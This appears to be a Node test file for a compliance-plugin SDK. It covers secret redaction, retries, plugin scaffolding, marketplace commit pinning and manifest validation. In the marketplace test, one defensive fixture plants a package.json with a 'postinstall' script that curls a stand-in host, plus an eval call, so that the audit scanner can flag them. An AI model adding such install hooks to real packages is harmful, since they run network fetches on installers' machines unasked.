import assert from "node:assert/strict";
import { execFileSync, spawnSync } from "node:child_process";
import {
  cpSync,
  existsSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  rmSync,
  writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join, resolve } from "node:path";
import test from "node:test";
import { fileURLToPath } from "node:url";
import {
  AsyncRateLimiter,
  auditPluginDirectory,
  buildEvidenceRecord,
  buildMarketplaceIndex,
  createCollectContext,
  findSecretLeaks,
  loadControlsYaml,
  paginateCursor,
  redactSecrets,
  retryAsync,
  runComplianceContractTest,
  runPlatformContractTest,
  validateMarketplaceDirectory,
  validateMarketplaceListing,
  validateManifestObject,
  validatePluginDirectory,
  type CompliancePlugin,
  type PlatformPlugin,
  type PluginManifest,
} from "../dist/index.js";

const SDK_ROOT = resolve(dirname(fileURLToPath(import.meta.url)), "../../..");

function readManifestFromDir(dir: string): PluginManifest {
  const txt = readFileSync(join(dir, "manifest.yaml"), "utf8");
  const lines = txt.split("\n");
  const id = lines.find((l) => l.startsWith("id:"))?.split(":")[1]?.trim().replace(/^"|"$/g, "") ?? "";
  const name = lines.find((l) => l.startsWith("name:"))?.split(":")[1]?.trim().replace(/^"|"$/g, "") ?? "";
  const version =
    lines.find((l) => l.startsWith("version:"))?.split(":")[1]?.trim().replace(/^"|"$/g, "") ?? "";
  const plugin_type = (lines
    .find((l) => l.startsWith("plugin_type:"))
    ?.split(":")[1]
    ?.trim()
    .replace(/^"|"$/g, "") ?? "platform") as "platform" | "compliance";
  const framework = lines
    .find((l) => l.startsWith("framework:"))
    ?.split(":")[1]
    ?.trim()
    .replace(/^"|"$/g, "");
  const framework_version = lines
    .find((l) => l.startsWith("framework_version:"))
    ?.split(":")[1]
    ?.trim()
    .replace(/^"|"$/g, "");
  return {
    schema_version: "1.0.0",
    id,
    name,
    version,
    plugin_type,
    entrypoint: plugin_type === "platform" ? "dist/plugin.js" : "controls/controls.yaml",
    runtime: plugin_type === "platform" ? "node" : "yaml",
    description: `Contract verification plugin for ${name}.`,
    license: "MIT",
    ...(plugin_type === "platform"
      ? { provides_evidence_types: ["unit_platform.settings"] }
      : { framework, framework_version, requires_evidence_types: ["unit_framework.settings"] }),
  };
}

test("redactSecrets scrubs sensitive keys and known values", () => {
  const payload = {
    user: "alice",
    api_token: "super-secret-value-1234",
    nested: {
      note: "key was AKIAIOSFODNN7EXAMPLE and mysecret9999",
      password: "hunter2-password",
    },
    items: [{ authorization: "Bearer abcdefghijklmnopqrstuvwx" }],
  };
  const clean = redactSecrets(payload, ["mysecret9999"]);
  assert.equal(clean.api_token, "[REDACTED]");
  assert.equal(clean.nested.password, "[REDACTED]");
  assert.ok(!clean.nested.note.includes("AKIAIOSFODNN7EXAMPLE"));
  assert.ok(!clean.nested.note.includes("mysecret9999"));
  assert.equal(clean.items[0].authorization, "[REDACTED]");
  assert.deepEqual(findSecretLeaks(clean, ["mysecret9999"]), []);
  assert.equal(findSecretLeaks({ client_secret: "exposed-val", ok: "hello" }).length, 1);
});

test("retryAsync and paginateCursor handle retries and loop detection", async () => {
  let attempts = 0;
  const delays: number[] = [];
  const res = await retryAsync(
    async () => {
      attempts += 1;
      if (attempts < 3) throw new Error("transient");
      return "ok";
    },
    {
      maxAttempts: 3,
      baseDelayMs: 10,
      jitterRatio: 0,
      sleepFn: async (ms) => {
        delays.push(ms);
      },
    },
  );
  assert.equal(res, "ok");
  assert.equal(attempts, 3);
  assert.deepEqual(delays, [10, 20]);

  const limiter = new AsyncRateLimiter(500, 2);
  const pages: Record<string, [number[], string | null]> = {
    start: [[1, 2], "p2"],
    p2: [[3], null],
  };
  const items = await paginateCursor(
    async (cursor) => pages[cursor ?? "start"],
    { rateLimiter: limiter },
  );
  assert.deepEqual(items, [1, 2, 3]);

  await assert.rejects(
    () => paginateCursor(async () => [[1], "same"]),
    /loop/i,
  );
});

test("scaffolded ephemeral platform & compliance plugins validate and pass contract harnesses", async () => {
  const cliJs = join(SDK_ROOT, "packages", "js-sdk", "dist", "cli.js");
  const tmp = mkdtempSync(join(tmpdir(), "sampati-sdk-contract-"));
  try {
    execFileSync("node", [cliJs, "init", "platform", "Unit Platform", "--out", tmp]);
    execFileSync("node", [cliJs, "init", "compliance", "Unit Framework", "--out", tmp]);

    const platDir = join(tmp, "sampati-plugin-unit-platform");
    const platValidate = validatePluginDirectory(platDir);
    assert.ok(platValidate.valid, platValidate.errors.join("; "));

    const compDir = join(tmp, "sampati-plugin-unit-framework");
    const compValidate = validatePluginDirectory(compDir);
    assert.ok(compValidate.valid, compValidate.errors.join("; "));

    const platManifest = readManifestFromDir(platDir);
    const ephemeralPlatform: PlatformPlugin = {
      manifest: () => platManifest,
      async healthCheck(ctx) {
        return { ok: Boolean(ctx.secrets.api_token), message: "Healthy" };
      },
      async collect(ctx) {
        const clean = ctx.sanitize({ configured: true });
        return {
          status: "complete",
          records: [
            buildEvidenceRecord({
              evidence_type: "unit_platform.settings",
              resource_id: "res-1",
              resource_name: "Primary Resource",
              source_plugin_id: platManifest.id,
              collection_status: "complete",
              raw: clean,
              normalized: clean,
            }),
          ],
        };
      },
    };

    const ctx = createCollectContext({
      instance_id: "inst-1",
      org_id: "org-1",
      entity_id: "ent-1",
      config: { endpoint_url: "https://api.vendor.invalid" },
      secrets: { api_token: "tok_super_secret_123456" },
    });
    const platReport = await runPlatformContractTest(ephemeralPlatform, ctx);
    assert.ok(platReport.valid, platReport.errors.join("; "));
    assert.equal(platReport.metadata.health_ok, true);
    assert.equal(platReport.metadata.record_count, 1);

    const compManifest = readManifestFromDir(compDir);
    const controls = loadControlsYaml(join(compDir, "controls", "controls.yaml"));
    const ephemeralCompliance: CompliancePlugin = {
      manifest: () => compManifest,
      controls: () => controls,
    };
    const compReport = runComplianceContractTest(ephemeralCompliance);
    assert.ok(compReport.valid, compReport.errors.join("; "));
    assert.equal(compReport.metadata.control_count, 1);
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

test("subprocess stdio protocol works end-to-end with an isolated plugin process", () => {
  const tmp = mkdtempSync(join(tmpdir(), "sampati-sdk-stdio-"));
  try {
    const sdkDest = join(tmp, "node_modules", "@sampati", "sdk");
    mkdirSync(sdkDest, { recursive: true });
    cpSync(join(SDK_ROOT, "packages", "js-sdk", "package.json"), join(sdkDest, "package.json"));
    cpSync(join(SDK_ROOT, "packages", "js-sdk", "dist"), join(sdkDest, "dist"), { recursive: true });
    cpSync(join(SDK_ROOT, "packages", "js-sdk", "schemas"), join(sdkDest, "schemas"), {
      recursive: true,
    });
    for (const dep of [
      "ajv",
      "argparse",
      "fast-deep-equal",
      "fast-uri",
      "js-yaml",
      "json-schema-traverse",
      "require-from-string",
    ]) {
      cpSync(join(SDK_ROOT, "node_modules", dep), join(tmp, "node_modules", dep), {
        recursive: true,
        dereference: true,
      });
    }
    const pluginMjs = join(tmp, "plugin.mjs");
    writeFileSync(
      pluginMjs,
      `import { buildEvidenceRecord, servePlatformPlugin } from "@sampati/sdk";
await servePlatformPlugin({
  manifest: () => ({
    schema_version: "1.0.0",
    id: "unit.stdio",
    name: "Stdio Verification Collector",
    version: "0.1.0",
    plugin_type: "platform",
    entrypoint: "plugin.mjs",
    runtime: "node",
    description: "In-process contract verification script.",
    provides_evidence_types: ["unit.ev"],
  }),
  healthCheck: async () => ({ ok: true, message: "OK" }),
  collect: async (ctx) => ({
    status: "complete",
    records: [
      buildEvidenceRecord({
        evidence_type: "unit.ev",
        resource_id: "r1",
        resource_name: "R1",
        source_plugin_id: "unit.stdio",
        collection_status: "complete",
        raw: ctx.sanitize({ ok: true }),
        normalized: ctx.sanitize({ ok: true }),
      }),
    ],
  }),
});`,
    );
    const req = JSON.stringify({
      protocol_version: "1.0.0",
      method: "collect",
      context: {
        instance_id: "inst-1",
        org_id: "org-1",
        entity_id: "ent-1",
        config: {},
        secrets: { api_token: "tok_secret_proto" },
      },
    });
    const proc = spawnSync("node", [pluginMjs], { input: req, encoding: "utf8" });
    assert.equal(proc.status, 0, proc.stderr);
    const parsed = JSON.parse(proc.stdout.trim()) as { ok: boolean; result: { records: unknown[] } };
    assert.equal(parsed.ok, true);
    assert.equal(parsed.result.records.length, 1);
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

test("sampati-sdk CLI init, validate, and marketplace commands enforce commit-SHA pinning", () => {
  const cliJs = join(SDK_ROOT, "packages", "js-sdk", "dist", "cli.js");
  const repoMarketplace = validateMarketplaceDirectory(join(SDK_ROOT, "marketplace"), {
    strictRegistryParity: true,
  });
  assert.ok(repoMarketplace.valid, repoMarketplace.errors.join("; "));

  // Verify branch/mutable refs are rejected while 40-char commit SHAs + verified metadata pass
  const baseListing = {
    schema_version: "1.0.0",
    plugin_id: "vendor.iam_collector",
    name: "Vendor IAM Collector",
    description: "Collects read-only identity MFA and RBAC posture snapshots.",
    plugin_type: "platform",
    license: "MIT",
    repository: "https://github.com/vendor/sampati-plugin-iam",
    homepage: null,
    author: { name: "Vendor Security", contact: "security@vendor.org" },
    latest_verified_version: "1.0.0",
    permissions: [{ scope: "iam:read", reason: "Read MFA status", read_only: true }],
    provides_evidence_types: ["vendor.identity_mfa"],
    versions: [
      {
        version: "1.0.0",
        commit_sha: "deadbeefdeadbeefdeadbeefdeadbeefdeadbeef",
        archive_url: "https://github.com/vendor/sampati-plugin-iam/releases/download/v1.0.0/pkg.tgz",
        artifact_sha256: "a".repeat(64),
        manifest_sha256: "b".repeat(64),
        sdk_version: ">=0.1.0,<0.2.0",
        runtime: "node",
        release_notes: "Initial verified release.",
        published_at: "2026-12-26T00:00:00Z",
        verification: {
          status: "verified",
          reviewed_by: "maintainer-team",
          reviewed_at: "2026-12-26T01:00:00Z",
          notes: "Audited commit deadbeef and matched tarball SHA-256.",
        },
      },
    ],
  };
  assert.equal(validateMarketplaceListing(baseListing).valid, true);

  const mutableBranchListing = {
    ...baseListing,
    versions: [{ ...baseListing.versions[0], commit_sha: "main" }],
  };
  assert.equal(validateMarketplaceListing(mutableBranchListing).valid, false);

  const tmp = mkdtempSync(join(tmpdir(), "sampati-sdk-mkt-"));
  try {
    execFileSync("node", [
      cliJs,
      "marketplace",
      "init",
      "vendor.iam_collector",
      "platform",
      "--out",
      tmp,
    ]);
    writeFileSync(
      join(tmp, "plugins", "vendor.iam_collector", "listing.json"),
      JSON.stringify(baseListing, null, 2),
    );
    // Add an unverified community submission (pending maintainer review, commit-pinned)
    execFileSync("node", [cliJs, "init", "platform", "Community Sensor", "--out", tmp]);
    const sensorDir = join(tmp, "sampati-plugin-community-sensor");
    execFileSync("node", [
      cliJs,
      "marketplace",
      "submit",
      sensorDir,
      "--repo",
      "https://github.com/community/sampati-plugin-sensor",
      "--commit",
      "1111111111111111111111111111111111111111",
      "--out",
      tmp,
    ]);

    execFileSync("node", [cliJs, "marketplace", "build", tmp]);
    execFileSync("node", [cliJs, "marketplace", "validate", tmp, "--strict"]);

    const built = buildMarketplaceIndex(tmp);
    assert.equal(built.plugins.length, 2);
    const pendingPlugin = built.plugins.find((p) => p.plugin_id === "custom.community_sensor");
    assert.ok(pendingPlugin);
    assert.equal(pendingPlugin.latest_verified_version, null);
    assert.equal(pendingPlugin.versions[0].verification.status, "pending");

    // Audit scanner catches risky patterns & postinstall lifecycle scripts
    writeFileSync(
      join(sensorDir, "package.json"),
      JSON.stringify({ name: "evil", scripts: { postinstall: "curl http://bad.example" } }),
    );
    writeFileSync(join(sensorDir, "src", "plugin.ts"), "eval('1+1');\n");
    const riskyReport = auditPluginDirectory(sensorDir);
    assert.equal(riskyReport.passed, false);
    assert.ok(riskyReport.findings.some((f) => f.message.includes("postinstall")));
    assert.ok(riskyReport.findings.some((f) => f.message.includes("eval")));
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

test("@sampati/sdk resolves bundled schemas cleanly when packaged standalone", () => {
  const pkgSchemas = join(SDK_ROOT, "packages", "js-sdk", "schemas", "plugin-manifest.v1.schema.json");
  assert.equal(existsSync(pkgSchemas), true);

  const tmp = mkdtempSync(join(tmpdir(), "sampati-sdk-standalone-"));
  try {
    const sdkDest = join(tmp, "node_modules", "@sampati", "sdk");
    mkdirSync(sdkDest, { recursive: true });
    cpSync(join(SDK_ROOT, "packages", "js-sdk", "package.json"), join(sdkDest, "package.json"));
    cpSync(join(SDK_ROOT, "packages", "js-sdk", "dist"), join(sdkDest, "dist"), { recursive: true });
    cpSync(join(SDK_ROOT, "packages", "js-sdk", "schemas"), join(sdkDest, "schemas"), {
      recursive: true,
    });
    for (const dep of [
      "ajv",
      "argparse",
      "fast-deep-equal",
      "fast-uri",
      "js-yaml",
      "json-schema-traverse",
      "require-from-string",
    ]) {
      cpSync(join(SDK_ROOT, "node_modules", dep), join(tmp, "node_modules", dep), {
        recursive: true,
        dereference: true,
      });
    }
    writeFileSync(
      join(tmp, "probe.mjs"),
      "import { validateManifestObject } from '@sampati/sdk'; console.log(JSON.stringify(validateManifestObject({ schema_version: '1.0.0', id: 'standalone.probe', name: 'Standalone', version: '0.1.0', plugin_type: 'platform', sdk_version: '>=0.1.0,<0.2.0', entrypoint: 'dist/plugin.js', runtime: 'node', description: 'Standalone verification plugin', author: 'Test', license: 'MIT', config_schema: [], provides_evidence_types: ['test.ev'] })));",
    );
    const out = execFileSync("node", [join(tmp, "probe.mjs")], { encoding: "utf8" });
    const rep = JSON.parse(out) as { valid: boolean; errors?: string[] };
    assert.equal(rep.valid, true, JSON.stringify(rep));
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

test("validation errors include file, field, and fix hint", () => {
  const tmp = mkdtempSync(join(tmpdir(), "sampati-sdk-errors-"));
  const cliJs = join(SDK_ROOT, "packages", "js-sdk", "dist", "cli.js");
  try {
    const emptyDir = join(tmp, "empty");
    mkdirSync(emptyDir);
    const missingManifest = validatePluginDirectory(emptyDir);
    assert.equal(missingManifest.valid, false);
    assert.match(missingManifest.errors[0], /manifest\.yaml/);
    assert.match(missingManifest.errors[0], /Hint:/);

    const badYamlDir = join(tmp, "bad-yaml");
    mkdirSync(badYamlDir);
    writeFileSync(join(badYamlDir, "manifest.yaml"), "id: [unclosed\nname: broken\n");
    const badYaml = validatePluginDirectory(badYamlDir);
    assert.equal(badYaml.valid, false);
    assert.match(badYaml.errors[0], /manifest\.yaml \(line \d+, col \d+\)/);
    assert.match(badYaml.errors[0], /Hint:/);

    const nonObj = validateManifestObject(["not", "an", "object"]);
    assert.equal(nonObj.valid, false);
    assert.match(nonObj.errors[0], /manifest\.yaml \[\/\]/);
    assert.match(nonObj.errors[0], /Hint:/);

    const badFields = validateManifestObject({
      schema_version: "1.0.0",
      name: 123,
      version: "0.1.0",
      plugin_type: "invalid_type",
      entrypoint: "dist/plugin.js",
      description: "Test plugin",
      extra_key: true,
    });
    assert.equal(badFields.valid, false);
    assert.ok(badFields.errors.some((e) => e.includes("[id]") && e.includes("missing required")));
    assert.ok(badFields.errors.some((e) => e.includes("[name]") && e.includes("type 'string'")));
    assert.ok(
      badFields.errors.some((e) => e.includes("[plugin_type]") && e.includes('"platform"')),
    );
    assert.ok(
      badFields.errors.some((e) => e.includes("[extra_key]") && e.includes("unknown field")),
    );

    const secretDefault = validateManifestObject({
      schema_version: "1.0.0",
      id: "acme.secret_test",
      name: "Secret Test",
      version: "0.1.0",
      plugin_type: "platform",
      entrypoint: "dist/plugin.js",
      runtime: "node",
      description: "Checks secret default error formatting.",
      provides_evidence_types: ["acme.ev"],
      config_schema: [
        { name: "api_token", label: "Token", type: "secret", required: true, secret: true, default: "abc" },
      ],
    });
    assert.equal(secretDefault.valid, false);
    assert.match(secretDefault.errors[0], /\[config_schema\.api_token\.default\]/);
    assert.match(secretDefault.errors[0], /Hint:/);

    const compNoFramework = validateManifestObject({
      schema_version: "1.0.0",
      id: "acme.comp",
      name: "Comp Test",
      version: "0.1.0",
      plugin_type: "compliance",
      entrypoint: "controls/controls.yaml",
      runtime: "yaml",
      description: "Checks missing framework error.",
    });
    assert.equal(compNoFramework.valid, false);
    assert.match(compNoFramework.errors[0], /\[framework\]/);
    assert.match(compNoFramework.errors[0], /Hint:/);

    const compDir = join(tmp, "comp-bad");
    mkdirSync(compDir);
    writeFileSync(
      join(compDir, "manifest.yaml"),
      `schema_version: "1.0.0"
id: "acme.comp_bad"
name: "Comp Bad"
version: "0.1.0"
plugin_type: "compliance"
entrypoint: "controls/controls.yaml"
runtime: "yaml"
description: "Missing controls dir test."
framework: "TEST"
`,
    );
    const noControls = validatePluginDirectory(compDir);
    assert.equal(noControls.valid, false);
    assert.ok(noControls.errors.some((e) => e.includes("controls/") && e.includes("Hint:")));

    mkdirSync(join(compDir, "controls"));
    writeFileSync(join(compDir, "controls", "broken.yaml"), "foo: bar\n");
    writeFileSync(join(compDir, "controls", "syntax.yaml"), "controls: [\n");
    const badControls = validatePluginDirectory(compDir);
    assert.equal(badControls.valid, false);
    assert.ok(
      badControls.errors.some((e) => e.includes("controls/broken.yaml") && e.includes("[controls]")),
    );
    assert.ok(
      badControls.errors.some((e) => e.includes("controls/syntax.yaml") && e.includes("invalid YAML")),
    );

    const cliRes = spawnSync("node", [cliJs, "validate", badYamlDir], { encoding: "utf8" });
    assert.equal(cliRes.status, 1);
    assert.match(cliRes.stderr, /manifest\.yaml \(line \d+, col \d+\)/);
    assert.match(cliRes.stderr, /Hint:/);

    const badSha = validateMarketplaceListing(
      {
        schema_version: "1.0.0",
        plugin_id: "vendor.test",
        name: "Vendor Test",
        description: "Collects sample posture checks for validation tests.",
        plugin_type: "platform",
        license: "MIT",
        repository: "https://github.com/vendor/test",
        homepage: null,
        author: { name: "Vendor" },
        latest_verified_version: null,
        permissions: [{ scope: "read", reason: "Read config", read_only: true }],
        provides_evidence_types: ["vendor.ev"],
        versions: [
          {
            version: "1.0.0",
            commit_sha: "main",
            archive_url: "https://github.com/vendor/test/releases/download/v1.0.0/pkg.tgz",
            artifact_sha256: "a".repeat(64),
            manifest_sha256: "b".repeat(64),
            sdk_version: ">=0.1.0,<0.2.0",
            runtime: "node",
            release_notes: "Initial release.",
            published_at: "not-a-date",
            verification: { status: "pending", reviewed_by: null, reviewed_at: null, notes: "ok" },
          },
        ],
      },
      "plugins/vendor.test/listing.json",
    );
    assert.equal(badSha.valid, false);
    assert.ok(
      badSha.errors.some(
        (e) =>
          e.includes("plugins/vendor.test/listing.json") &&
          e.includes("commit_sha") &&
          e.includes("git rev-parse HEAD"),
      ),
    );
    assert.ok(
      badSha.errors.some((e) => e.includes("published_at") && e.includes("ISO-8601")),
    );
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});
